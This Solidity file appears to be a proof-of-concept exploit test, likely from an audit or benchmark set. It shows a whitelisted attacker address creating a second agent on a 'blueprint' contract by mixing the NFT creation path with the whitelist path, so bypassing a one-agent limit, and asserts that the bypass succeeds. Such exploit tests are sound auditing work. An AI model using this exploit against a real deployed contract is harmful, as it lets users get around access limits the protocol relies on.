// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_96_L13_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }
}

contract Exploit_96_L13_r1 is ExhibitHarness {
    SimpleNFT_96_L13_r1 internal nft;
    address internal attacker = address(0xBEEF);
    bytes32 internal constant PROJ1 = keccak256("proj1");
    bytes32 internal constant PROJ2 = keccak256("proj2");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setup();

        // First agent via NFT path: no payment, whitelist status untouched.
        vm.prank(attacker);
        blueprint.createAgentWithNFT(PROJ1, "proposal1", address(0), "server1", 1);

        assertEq(uint256(uint8(blueprint.whitelistUsers(attacker))), 1, "whitelist status changed");

        // Second agent via whitelist path: should be blocked by one-agent rule.
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            PROJ2,
            "proposal2",
            address(0),
            "server2",
            2
        );
        vm.prank(attacker);
        bool ok = _bypass("whitelistedSecondAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(blueprint.totalDeploymentRequest(), 2, "second agent not created");
    }

    function _setup() private {
        nft = new SimpleNFT_96_L13_r1();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
    }
}
